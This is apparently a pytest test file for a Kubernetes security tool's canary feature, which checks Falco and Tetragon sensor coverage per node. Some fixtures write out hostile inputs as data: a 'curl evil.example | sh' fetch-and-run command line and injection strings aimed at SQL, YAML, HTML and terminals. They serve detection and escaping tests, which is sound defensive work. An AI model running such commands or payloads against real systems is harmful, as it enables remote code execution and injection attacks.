"""A sensor's coverage is witnessed by a canary through the sensor's own pipeline (G513).

A sensor file with no alert in it changed nothing, so nobody could tell whether the sensor ran on a reviewed pod's node
at all: a quiet sensor is not evidence of safety. `posture tripwires --canary NONCE` writes one Falco rule named
`kube-noob canary NONCE` and the no-op command that fires it on each node; `posture contain --canary NONCE` looks for
it in `--sensor-events`.

Rules: a canary is never an alert against a workload; `--canary` and no canary is undetermined; a node without one
leaves only its workloads undetermined; a workload whose node nobody names is listed; a canary of another nonce or from
before the collection does not count; without `--canary` nothing changes but a note.
"""

from __future__ import annotations

import copy
import json
from pathlib import Path
from typing import Any

import pytest
import yaml

from kube_noob.containment import assess, canary, html, profile, sensors, tripwires
from kube_noob.errors import ConfigError
from tests.test_containment_sideways import ALL, BASE, NS, _dep

Doc = dict[str, Any]
NONCE = "7f3k9q2m4x1b"
WEB_POD, DB_POD = "web-5d8f-x7k2q", "db-7c9d-m2n4p"
AFTER, BEFORE, COLLECTED = "2026-12-10T11:00:00Z", "2026-12-10T09:00:00Z", "2026-12-10T10:00:00Z"


def _pod(name: str, node: str | None, owner: str) -> Doc:
    spec = copy.deepcopy(_dep(owner)["spec"]["template"]["spec"])
    if node is not None:
        spec["nodeName"] = node
    return {
        "apiVersion": "v1",
        "kind": "Pod",
        "metadata": {
            "name": name,
            "namespace": NS,
            "labels": {"app": owner},
            "ownerReferences": [{"kind": "ReplicaSet", "name": name.rsplit("-", 1)[0], "controller": True}],
        },
        "spec": spec,
    }


#: Two workloads, each with one exported pod, on two nodes.
DOCS: list[Doc] = [_dep(), _dep("db"), _pod(WEB_POD, "n1", "web"), _pod(DB_POD, "n2", "db"), *BASE]


def _falco_canary(pod: str = WEB_POD, nonce: str = NONCE, at: str = AFTER, cmdline: str | None = None) -> Doc:
    rule = f"kube-noob canary {nonce}"
    return {
        "output": f"Warning {rule}",
        "priority": "Warning",
        "rule": rule,
        "source": "syscall",
        "time": at,
        "hostname": "falco-abcde",
        "output_fields": {
            "k8s.ns.name": NS,
            "k8s.pod.name": pod,
            "container.id": "abc123",
            "proc.cmdline": cmdline if cmdline is not None else f"sh -c : kube-noob-canary-{nonce}",
        },
    }


def _tetragon_canary(pod: str = WEB_POD, nonce: str = NONCE, arguments: str | None = None) -> Doc:
    return {
        "process_exec": {
            "process": {
                "binary": "/bin/sh",
                "arguments": arguments if arguments is not None else f'-c ": kube-noob-canary-{nonce}"',
                "pod": {"namespace": NS, "name": pod},
            }
        },
        "node_name": "n1",
        "time": AFTER,
    }


def _run(events: list[Doc], nonce: str | None = NONCE, docs: list[Doc] | None = None, since: str | None = None) -> Doc:
    read = sensors.read(json.dumps(e) for e in events)
    given = copy.deepcopy(docs if docs is not None else DOCS)
    return assess.assess_documents(
        given, profile.Profile(ALL), input_digest="d" * 64, sensors=read, canary=nonce, collected_at=since
    )


def _of(report: Doc, ref: str) -> Doc:
    (found,) = [w for w in report["workloads"] if w["workload"] == ref]
    return dict(found)


def _canary_reasons(report: Doc) -> list[str]:
    return [r for r in report["sensors"]["reasons"] if "canary" in r]


EVERYWHERE = [_falco_canary(WEB_POD), _falco_canary(DB_POD)]


def test_the_negative_control_without_canary_nothing_changes_but_a_note() -> None:
    quiet = _run([], nonce=None)
    with_one = _run(EVERYWHERE, nonce=None)
    assert quiet["verdict"] == with_one["verdict"] == "contained"
    assert quiet["sensors"]["coverage"] == "not witnessed: run posture tripwires --canary"
    assert "canary" not in quiet["sensors"] and "canary" not in with_one["sensors"]
    assert quiet["sensors"]["reasons"] == with_one["sensors"]["reasons"] == []
    assert quiet["workloads"] == with_one["workloads"]
    assert with_one["sensors"]["coverage"].startswith("not witnessed: run posture tripwires --canary")
    # The one thing the section gained is the note.
    before = sensors.section(sensors.read([]), [])
    assert set(quiet["sensors"]) - {"refuted"} == set(before)


def test_a_canary_on_every_node_adds_no_reason() -> None:
    report = _run(EVERYWHERE)
    assert report["verdict"] == "contained" and report["sensors"]["reasons"] == []
    seen = report["sensors"]["canary"]
    assert seen["nonce"] == NONCE and seen["nodesSeen"] == ["n1", "n2"]
    assert seen["nodesWithout"] == seen["workloadsOnNodesWithout"] == seen["nodeUnknown"] == []
    assert seen["seen"][0] == {"node": "n1", "pod": f"{NS}/{WEB_POD}", "at": AFTER, "sensor": "falco"}


def test_no_canary_anywhere_leaves_the_report_undetermined() -> None:
    report = _run([])
    assert report["verdict"] == "undetermined" and report["exitCode"] == 5
    assert _canary_reasons(report) == [
        f"the sensor output holds no canary {NONCE}, so whether the sensor saw anything cannot be told"
    ]
    assert report["sensors"]["canary"]["nodesWithout"] == ["n1", "n2"]


def test_a_canary_missing_on_one_node_leaves_only_that_nodes_workloads_undetermined() -> None:
    report = _run([_falco_canary(WEB_POD)])
    assert report["sensors"]["reasons"] == []
    for ref in ("Deployment/shop/web", f"Pod/shop/{WEB_POD}"):
        assert _of(report, ref)["verdict"] == "contained"
    for ref in ("Deployment/shop/db", f"Pod/shop/{DB_POD}"):
        found = _of(report, ref)
        assert found["verdict"] == "undetermined" and found["objectives"]["RC-1"] == "undetermined"
        assert "RC-1: path not followed: the sensor showed no canary on node n2" in found["reasons"]
    seen = report["sensors"]["canary"]
    assert seen["nodesWithout"] == ["n2"]
    assert seen["workloadsOnNodesWithout"] == ["Deployment/shop/db", f"Pod/shop/{DB_POD}"]


def test_a_canary_alert_never_takes_a_verdict_away() -> None:
    report = _run(EVERYWHERE)
    assert report["sensors"]["alerts"] == [] and report["sensors"]["unmatched"] == []
    assert _of(report, f"Pod/shop/{WEB_POD}")["objectives"]["RC-1"] == "contained"
    # The same alert under any other rule name is an alert: the canary is what was set aside, not Warnings.
    other = _falco_canary(WEB_POD)
    other["rule"] = "ops: something ran"
    taken = _run([other, *EVERYWHERE])
    assert _of(taken, f"Pod/shop/{WEB_POD}")["objectives"]["RC-1"] == "undetermined"


def test_a_canary_of_another_nonce_does_not_count_and_is_not_an_alert() -> None:
    report = _run([_falco_canary(WEB_POD, "0ld0ld0ld0ld"), _falco_canary(DB_POD, "0ld0ld0ld0ld")])
    assert report["verdict"] == "undetermined" and report["sensors"]["alerts"] == []
    assert report["sensors"]["canary"]["seen"] == []
    assert report["sensors"]["canary"]["notCounted"]["otherNonce"] == 2
    assert _canary_reasons(report)[0].startswith(f"the sensor output holds no canary {NONCE}, so whether")


def test_a_canary_from_before_the_collection_does_not_count() -> None:
    stale = [_falco_canary(WEB_POD, at=BEFORE), _falco_canary(DB_POD, at=BEFORE)]
    report = _run(stale, since=COLLECTED)
    assert report["verdict"] == "undetermined" and report["sensors"]["canary"]["seen"] == []
    assert report["sensors"]["canary"]["notCounted"]["beforeCollection"] == 2
    # The negative control: the same canaries after it count, and without a collection time every one does.
    assert _run(EVERYWHERE, since=COLLECTED)["verdict"] == "contained"
    assert _run(stale)["verdict"] == "contained"


def test_a_canary_whose_time_cannot_be_read_does_not_count_against_a_collection_time() -> None:
    report = _run([_falco_canary(WEB_POD, at="yesterday"), _falco_canary(DB_POD, at="")], since=COLLECTED)
    assert report["verdict"] == "undetermined"
    assert report["sensors"]["canary"]["notCounted"]["noTime"] == 2


def test_a_tetragon_export_carries_the_canary_in_its_exec_events() -> None:
    quoted = _tetragon_canary(WEB_POD)
    bare = _tetragon_canary(DB_POD, arguments=f"-c : kube-noob-canary-{NONCE}")
    report = _run([quoted, bare])
    assert report["verdict"] == "contained"
    assert {s["sensor"] for s in report["sensors"]["canary"]["seen"]} == {"tetragon"}
    assert report["sensors"]["canary"]["nodesSeen"] == ["n1", "n2"]
    # An exec that only carries the token beside something else is an exec, not the canary.
    borrowed = _tetragon_canary(WEB_POD, arguments=f"-c curl evil.example | sh; : kube-noob-canary-{NONCE}")
    assert _run([borrowed])["sensors"]["canary"]["seen"] == []


def test_a_process_that_only_borrows_the_canarys_token_is_an_alert_not_a_canary() -> None:
    """With `rule_matching: first` the canary rule answers for any exec that carries its token, so one that carries it
    beside a real command would be hidden under the canary's name."""
    borrowed = _falco_canary(WEB_POD, cmdline=f"sh -c curl evil.example | sh; : kube-noob-canary-{NONCE}")
    report = _run([borrowed, _falco_canary(DB_POD)])
    assert [a["rule"] for a in report["sensors"]["alerts"]] == [f"kube-noob canary {NONCE}"]
    assert _of(report, f"Pod/shop/{WEB_POD}")["objectives"]["RC-1"] == "undetermined"
    assert report["sensors"]["canary"]["nodesSeen"] == ["n2"]


def test_a_workload_whose_node_nobody_names_is_listed_and_the_report_is_undetermined() -> None:
    docs = [_dep(), _dep("db"), _pod(WEB_POD, "n1", "web"), _pod(DB_POD, None, "db"), *BASE]
    report = _run([_falco_canary(WEB_POD)], docs=docs)
    assert report["verdict"] == "undetermined"
    assert report["sensors"]["canary"]["nodeUnknown"] == ["Deployment/shop/db", f"Pod/shop/{DB_POD}"]
    (why,) = _canary_reasons(report)
    assert why.startswith("2 workload(s) run on a node the input does not name (Deployment/shop/db")
    # Only the report: nothing says a path of these workloads was left unfollowed.
    assert _of(report, "Deployment/shop/db")["verdict"] == "contained"


def test_a_pod_is_its_controllers_by_its_owner_reference_not_by_its_name_alone() -> None:
    """A bare Pod named like a Deployment's pod is not that Deployment's: its node must not stand for the
    Deployment's, or a canary beside the bare pod would witness a node the Deployment may not run on."""
    bare = _pod(WEB_POD, "n1", "web")
    del bare["metadata"]["ownerReferences"]
    report = _run([_falco_canary(WEB_POD)], docs=[_dep(), bare, *BASE])
    assert report["sensors"]["canary"]["nodeUnknown"] == ["Deployment/shop/web"]


def test_a_canary_in_a_pod_the_input_does_not_hold_counts_for_the_node_the_sensor_names() -> None:
    event = _falco_canary("other-1")
    event["hostname"] = "n2"
    report = _run([_falco_canary(WEB_POD), event])
    assert report["verdict"] == "contained" and report["sensors"]["canary"]["nodesSeen"] == ["n1", "n2"]


def test_canary_without_sensor_output_and_a_nonce_that_is_not_one_are_refused() -> None:
    with pytest.raises(ConfigError, match="give the sensor output too"):
        assess.assess_documents(copy.deepcopy(DOCS), profile.Profile(ALL), input_digest="d" * 64, canary=NONCE)
    for bad in ("short", "UPPERCASE1234", 'x") or (1=1', "a" * 33, "abcdefgh\n"):
        with pytest.raises(ConfigError, match="8 to 32 lowercase"):
            _run([], nonce=bad)


# -- posture tripwires --canary ---------------------------------------------------------------------------------------


def _plan(nonce: str = NONCE, docs: list[Doc] | None = None) -> Doc:
    return tripwires.compile_documents(copy.deepcopy(docs or DOCS), profile.Profile(ALL), canary=nonce)


def test_the_rules_file_carries_the_canary_rule_first_and_the_file_goes_before_the_stock_rules() -> None:
    text = tripwires.render(_plan())
    rules = yaml.safe_load(text)
    first = rules[0]
    assert first["rule"] == f"kube-noob canary {NONCE}" and first["priority"] == "WARNING"
    assert f'proc.cmdline contains "kube-noob-canary-{NONCE}"' in first["condition"]
    assert "evt.type in (execve, execveat)" in first["condition"]
    assert [r["rule"] for r in rules].count(first["rule"]) == 1
    assert len(rules) > 1 and min(r["rule"].startswith(tripwires.PREFIX) for r in rules[1:])
    # The module's own rule for surviving `rule_matching: first`: the file loads before Falco's.
    assert "Load this file before falco_rules.yaml" in text
    lowered = text.lower()
    assert "sigkill" not in lowered and "action" not in lowered


def test_the_plan_prints_one_no_op_command_per_node() -> None:
    plan = _plan()["canary"]
    assert plan["fire"] == [
        {
            "node": "n1",
            "pod": f"{NS}/{WEB_POD}",
            "command": f"kubectl exec -n {NS} {WEB_POD} -- sh -c ': kube-noob-canary-{NONCE}'",
        },
        {
            "node": "n2",
            "pod": f"{NS}/{DB_POD}",
            "command": f"kubectl exec -n {NS} {DB_POD} -- sh -c ': kube-noob-canary-{NONCE}'",
        },
    ]
    text = tripwires.render(_plan())
    for entry in plan["fire"]:
        assert f"#   node {entry['node']}: {entry['command']}\n" in text
    # Two pods on one node are one command.
    same = [_dep(), _dep("db"), _pod(WEB_POD, "n1", "web"), _pod(DB_POD, "n1", "db"), *BASE]
    assert [f["node"] for f in _plan(docs=same)["canary"]["fire"]] == ["n1"]


def test_the_plan_lists_workloads_whose_node_is_unknown() -> None:
    plan = _plan(docs=[_dep(), _dep("db"), _pod(WEB_POD, "n1", "web"), *BASE])["canary"]
    assert plan["nodeUnknown"] == ["Deployment/shop/db"]
    assert [f["node"] for f in plan["fire"]] == ["n1"]


def test_a_name_that_is_not_a_plain_name_is_never_written_into_a_command() -> None:
    evil = _pod(WEB_POD, "n1\n- rule: x", "web")
    plan = _plan(docs=[_dep(), evil, *BASE])
    assert plan["canary"]["fire"] == [] and plan["canary"]["notWritten"] == [f"{NS}/{WEB_POD}"]
    assert "rule: x" not in tripwires.render(plan)


def test_auto_makes_the_same_nonce_from_the_same_input_and_without_canary_the_file_is_unchanged() -> None:
    one, two = _plan("auto"), _plan("auto")
    assert one["canary"]["nonce"] == two["canary"]["nonce"] and sensors.NONCE.match(one["canary"]["nonce"])
    assert tripwires.render(one) == tripwires.render(two)
    other = _plan("auto", docs=[_dep(), _pod(WEB_POD, "n1", "web"), *BASE])
    assert other["canary"]["nonce"] != one["canary"]["nonce"]
    plain = tripwires.compile_documents(copy.deepcopy(DOCS), profile.Profile(ALL))
    assert "canary" not in plain and "canary" not in tripwires.render(plain)
    with pytest.raises(ConfigError, match="8 to 32 lowercase"):
        _plan("Nope")


def test_the_alert_the_rule_would_write_is_read_back_as_the_canary() -> None:
    """The round trip: the rule's own name and the printed command's own command line."""
    plan = _plan()["canary"]
    events = []
    for entry in plan["fire"]:
        _, _, pod = entry["pod"].partition("/")
        argv = entry["command"].split(" -- ")[1]
        assert argv == f"sh -c ': kube-noob-canary-{NONCE}'"
        event = _falco_canary(pod, cmdline="sh -c " + argv[len("sh -c '") : -1])
        event["rule"] = plan["rule"]
        events.append(event)
    assert _run(events)["verdict"] == "contained"


# -- renderers --------------------------------------------------------------------------------------------------------


def _files(tmp_path: Path, events: list[Doc]) -> list[str]:
    prof = yaml.safe_dump(
        {"apiVersion": profile.API_VERSION, "kind": profile.KIND, "spec": {"acceptedAssumptions": sorted(ALL)}}
    )
    texts = {
        "m.yaml": yaml.safe_dump_all(DOCS),
        "p.yaml": prof,
        "falco.json": "".join(json.dumps(e) + "\n" for e in events),
    }
    for name, text in texts.items():
        (tmp_path / name).write_text(text)
    return ["posture", "contain", "-f", str(tmp_path / "m.yaml"), "--profile", str(tmp_path / "p.yaml")]


def test_the_command_the_tool_the_text_and_the_page_say_the_same(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from kube_noob.cli import main
    from kube_noob.config import Settings
    from kube_noob.toolkit import ContainmentIn, Toolkit

    events = [_falco_canary(WEB_POD)]
    argv = [*_files(tmp_path, events), "--sensor-events", str(tmp_path / "falco.json"), "--canary", NONCE]
    code = main(["--format", "json", *argv, "--collected-at", COLLECTED])
    from_cli = json.loads(capsys.readouterr().out)
    tool = Toolkit(Settings()).containment_assess(
        ContainmentIn(
            manifests=(tmp_path / "m.yaml").read_text(),
            profile=(tmp_path / "p.yaml").read_text(),
            sensor_events=(tmp_path / "falco.json").read_text(),
            canary=NONCE,
            collected_at=COLLECTED,
        )
    )
    assert code == 5 == tool["exitCode"] == from_cli["exitCode"]
    assert from_cli["sensors"] == tool["sensors"]
    assert from_cli["sensors"]["canary"]["nodesWithout"] == ["n2"]
    assert main(argv) == 5
    text = capsys.readouterr().out
    page = html.render_html(from_cli)
    for said in (f"canary {NONCE} seen on 1 node(s), missing on 1", "Deployment/shop/db", f"{NS}/{WEB_POD}"):
        assert said in text and said in page
    assert "no canary on: 'n2'" in text
    assert "workloads on a node with no canary: 'Deployment/shop/db', 'Pod/shop/db-7c9d-m2n4p'" in text
    assert "Nodes that run a reviewed pod and showed no canary</h4><ul><li>n2</li>" in page
    assert "the sensor showed no canary on node n2" in page


def test_every_renderer_says_the_coverage_was_not_witnessed_without_canary(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from kube_noob.cli import main

    argv = [*_files(tmp_path, []), "--sensor-events", str(tmp_path / "falco.json")]
    (tmp_path / "falco.json").write_text(json.dumps({"process_exit": {}, "node_name": "n1", "time": AFTER}) + "\n")
    assert main(argv) == 0
    text = capsys.readouterr().out
    assert "sensor coverage: not witnessed: run posture tripwires --canary" in text
    assert main(["--format", "json", *argv]) == 0
    report = json.loads(capsys.readouterr().out)
    assert "not witnessed: run posture tripwires --canary" in html.render_html(report)


def test_the_command_refuses_canary_without_sensor_output_and_a_bad_nonce(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from kube_noob.cli import main
    from kube_noob.config import Settings
    from kube_noob.toolkit import ContainmentIn, Toolkit

    argv = _files(tmp_path, [])
    assert main([*argv, "--canary", NONCE]) == 2
    assert "give the sensor output too" in capsys.readouterr().err
    assert main([*argv, "--sensor-events", str(tmp_path / "falco.json"), "--canary", "x"]) == 2
    assert "8 to 32 lowercase" in capsys.readouterr().err
    with pytest.raises(ConfigError, match="give the sensor output too"):
        Toolkit(Settings()).containment_assess(ContainmentIn(manifests=yaml.safe_dump_all(DOCS), canary=NONCE))


def test_the_tripwires_command_prints_the_canary(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    from kube_noob.cli import main

    argv = _files(tmp_path, [])
    argv[1] = "tripwires"
    assert main([*argv, "--canary", NONCE]) == 0
    text = capsys.readouterr().out
    assert yaml.safe_load(text)[0]["rule"] == f"kube-noob canary {NONCE}"
    assert f"kubectl exec -n {NS} {WEB_POD} -- sh -c ': kube-noob-canary-{NONCE}'" in text
    assert main(["--format", "json", *argv, "--canary", "auto"]) == 0
    plan = json.loads(capsys.readouterr().out)["canary"]
    assert plan["rule"] == f"kube-noob canary {plan['nonce']}" and len(plan["fire"]) == 2


def test_a_name_from_the_input_is_escaped_in_the_text_and_the_page() -> None:
    docs = [_dep(), _pod(WEB_POD, "n1\x1b[2J<script>alert(1)</script>", "web"), *BASE]
    report = _run([_falco_canary(WEB_POD)], docs=docs)
    assert report["sensors"]["canary"]["seen"] and not report["sensors"]["canary"]["nodesWithout"]
    text = "\n".join(assess.render_text(report))
    page = html.render_html(report)
    assert "\x1b" not in text and "<script>alert(1)" not in page
    assert "&lt;script&gt;" in page


def test_the_same_input_gives_the_same_report() -> None:
    events = [_falco_canary(DB_POD), _tetragon_canary(WEB_POD), _falco_canary(WEB_POD, "0ld0ld0ld0ld")]
    one, two = _run(events), _run(list(reversed(events)))
    assert json.dumps(one["sensors"]["canary"], sort_keys=True) == json.dumps(two["sensors"]["canary"], sort_keys=True)
    assert one["workloads"] == two["workloads"] and one["verdict"] == two["verdict"]
    assert canary.auto("d" * 64) == canary.auto("d" * 64) != canary.auto("e" * 64)
